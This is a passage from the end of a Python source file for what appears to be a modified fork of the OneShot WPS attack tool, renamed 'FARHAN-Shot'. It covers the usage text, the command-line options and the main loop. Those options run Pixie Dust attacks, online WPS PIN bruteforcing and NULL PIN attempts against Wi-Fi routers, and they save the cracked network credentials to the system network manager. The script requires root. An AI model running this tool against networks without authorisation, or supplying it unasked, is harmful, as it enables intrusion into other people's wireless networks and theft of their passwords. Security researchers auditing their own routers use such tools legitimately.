            print(f'{ok} RF-kill unblocked successfully')
            return True
        except (subprocess.CalledProcessError, FileNotFoundError) as e:
            print(f'{err} Failed to unblock RF-kill: {e}')
            return False
    if res.returncode == 0:
        return True
    if output:
        print(f'{err} {output}')
    return False


def die(msg):
    sys.stderr.write(msg + '\n')
    sys.exit(1)


def usage():
    return """
OneShot 0.0.2 (c) 2017 rofl0r, modded by Gtajisan 

%(prog)s <arguments>

Required arguments:
    -i, --interface=<wlan0>  : Name of the interface to use

Optional arguments:
    -b, --bssid=<mac>        : BSSID of the target AP
    -p, --pin=<wps pin>      : Use the specified pin (arbitrary string or 4/8 digit pin)
    -K, --pixie-dust         : Run Pixie Dust attack
    -B, --bruteforce         : Run online bruteforce attack
    --push-button-connect    : Run WPS push button connection

Advanced arguments:
    -d, --delay=<n>          : Set the delay between pin attempts [0]
    -w, --write              : Write AP credentials to the file on success
    -s, --save               : Save cracked credentials to system network manager (nmcli/Android)
    -c, --clear              : Clear terminal before each scan (default: on)
    --dts                    : Do NOT disable/enable Android Wi-Fi during attack
    -F, --pixie-force        : Run Pixiewps with --force option (bruteforce full range)
    -X, --show-pixie-cmd     : Always print Pixiewps command
    --vuln-list=<filename>   : Use custom file with vulnerable devices list ['vulnwsc.txt']
    --iface-down             : Down network interface when the work is finished
    -l, --loop               : Run in a loop
    -r, --reverse-scan       : Reverse order of networks in the list of networks. Useful on small displays
    --mtk-wifi               : Activate MediaTek Wi-Fi interface driver on startup and deactivate it on exit
                               (for internal Wi-Fi adapters implemented in MediaTek SoCs). Turn off Wi-Fi in the system settings before using this.
    -v, --verbose            : Verbose output

Notes:
    Use -p "" to attempt a NULL PIN attack (blank WPS PIN accepted by some routers).
    Bruteforce mode (-B) automatically probes NULL PIN before starting the half-by-half loop.
    Networks shown in dark green have WPS 1.0 — higher attack success probability.

Example:
    %(prog)s -i wlan0 -b 00:90:4C:C1:AC:21 -K
    %(prog)s -i wlan0 -b 00:90:4C:C1:AC:21 -p ""
    %(prog)s -i wlan0 -B -s -c
"""


if __name__ == '__main__':
    # Integrity check — script will not run if developer info is tampered with
    _verify_banner_integrity()

    import argparse

    parser = argparse.ArgumentParser(
        description='FARHAN-Shot 0.0.2 (c) 2017 rofl0r, modded by Gtajisan ',
        epilog='Example: %(prog)s -i wlan0 -b 00:90:4C:C1:AC:21 -K'
        )

    parser.add_argument(
        '-i', '--interface',
        type=str,
        required=True,
        help='Name of the interface to use'
        )
    parser.add_argument(
        '-b', '--bssid',
        type=str,
        help='BSSID of the target AP'
        )
    parser.add_argument(
        '-p', '--pin',
        type=str,
        help='Use the specified pin (arbitrary string, 4/8 digit pin, or "" for NULL PIN attack)'
        )
    parser.add_argument(
        '-K', '--pixie-dust',
        action='store_true',
        help='Run Pixie Dust attack'
        )
    parser.add_argument(
        '-F', '--pixie-force',
        action='store_true',
        help='Run Pixiewps with --force option (bruteforce full range)'
        )
    parser.add_argument(
        '-X', '--show-pixie-cmd',
        action='store_true',
        help='Always print Pixiewps command'
        )
    parser.add_argument(
        '-B', '--bruteforce',
        action='store_true',
        help='Run online bruteforce attack'
        )
    parser.add_argument(
        '--pbc', '--push-button-connect',
        action='store_true',
        help='Run WPS push button connection'
        )
    parser.add_argument(
        '-d', '--delay',
        type=float,
        help='Set the delay between pin attempts'
        )
    parser.add_argument(
        '-w', '--write',
        action='store_true',
        help='Write credentials to the file on success'
        )
    parser.add_argument(
        '--iface-down',
        action='store_true',
        help='Down network interface when the work is finished'
        )
    parser.add_argument(
        '--vuln-list',
        type=str,
        default=os.path.dirname(os.path.realpath(__file__)) + '/vulnwsc.txt',
        help='Use custom file with vulnerable devices list'
    )
    parser.add_argument(
        '-l', '--loop',
        action='store_true',
        help='Run in a loop'
    )
    parser.add_argument(
        '-r', '--reverse-scan',
        action='store_true',
        help='Reverse order of networks in the list of networks. Useful on small displays'
    )
    parser.add_argument(
        '--mtk-wifi',
        action='store_true',
        help='Activate MediaTek Wi-Fi interface driver on startup and deactivate it on exit '
             '(for internal Wi-Fi adapters implemented in MediaTek SoCs). '
             'Turn off Wi-Fi in the system settings before using this.'
    )
    parser.add_argument(
        '-v', '--verbose',
        action='store_true',
        help='Verbose output'
        )
    parser.add_argument(
        '-s', '--save',
        action='store_true',
        help='Save cracked AP credentials to the system network manager (nmcli / Android)'
        )
    parser.add_argument(
        '-c', '--clear',
        action='store_true',
        help='Clear the terminal screen before each network scan'
        )
    parser.add_argument(
        '--dts', '--dont-touch-settings',
        dest='dts',
        action='store_true',
        help='Do not disable/enable Android Wi-Fi during the attack'
        )

    args = parser.parse_args()

    if sys.hexversion < 0x03090F0:
        die("The program requires Python 3.9 and above")
    if os.getuid() != 0:
        die("Run it as root")

    if args.mtk_wifi:
        wmtWifi_device = Path("/dev/wmtWifi")
        if not wmtWifi_device.is_char_device():
            die("Unable to activate MediaTek Wi-Fi interface device (--mtk-wifi): "
                "/dev/wmtWifi does not exist or it is not a character device")
        wmtWifi_device.chmod(0o644)
        wmtWifi_device.write_text("1")

    if not ifaceUp(args.interface):
        die('Unable to up interface "{}"'.format(args.interface))

    while True:
        try:
            android_network = AndroidNetwork()

            # --dts / --dont-touch-settings: skip Android WiFi toggle
            if isAndroid() and not getattr(args, 'dts', False):
                android_network.storeAlwaysScanState()
                android_network.disableWifi()

            companion = Companion(
                args.interface,
                save_result=args.write,
                save_network=getattr(args, 'save', False),
                print_debug=args.verbose,
            )
            if args.pbc:
                companion.single_connection(pbc_mode=True)
            else:
                if not args.bssid:
                    try:
                        with open(args.vuln_list, 'r', encoding='utf-8') as file:
                            vuln_list = file.read().splitlines()
                    except FileNotFoundError:
                        vuln_list = []
                    scanner = WiFiScanner(args.interface, vuln_list)
                    if not args.loop:
                        print(f'{info} BSSID not specified (--bssid) — scanning for available networks')
                    # Pass --clear flag to control whether terminal is cleared between scans
                    network_info = scanner.prompt_network(clear=getattr(args, 'clear', True))
                    if network_info:
                        args.bssid = network_info[0]
                        args.ssid = network_info[1] if len(network_info) > 1 else None

                if args.bssid:
                    if args.bruteforce:
                        companion.smart_bruteforce(args.bssid, args.pin, args.delay)
                    else:
                        companion.single_connection(bssid=args.bssid, ssid=getattr(args, 'ssid', None),
                                                    pin=args.pin, pixiemode=args.pixie_dust,
                                                    showpixiecmd=args.show_pixie_cmd, pixieforce=args.pixie_force)
            if not args.loop:
                break
            else:
                args.bssid = None
        except KeyboardInterrupt:
            if args.loop:
                if input(f"\n{ask} Exit the script (otherwise continue to AP scan)? [N/y] ").lower() == 'y':
                    print(f"{info} Aborting…")
                    break
                else:
                    args.bssid = None
            else:
                print(f"\n{info} Aborting…")
                break
        finally:
            if isAndroid() and not getattr(args, 'dts', False):
                android_network.enableWifi()
    if args.iface_down:
        ifaceUp(args.interface, down=True)

    if args.mtk_wifi:
        wmtWifi_device.write_text("0")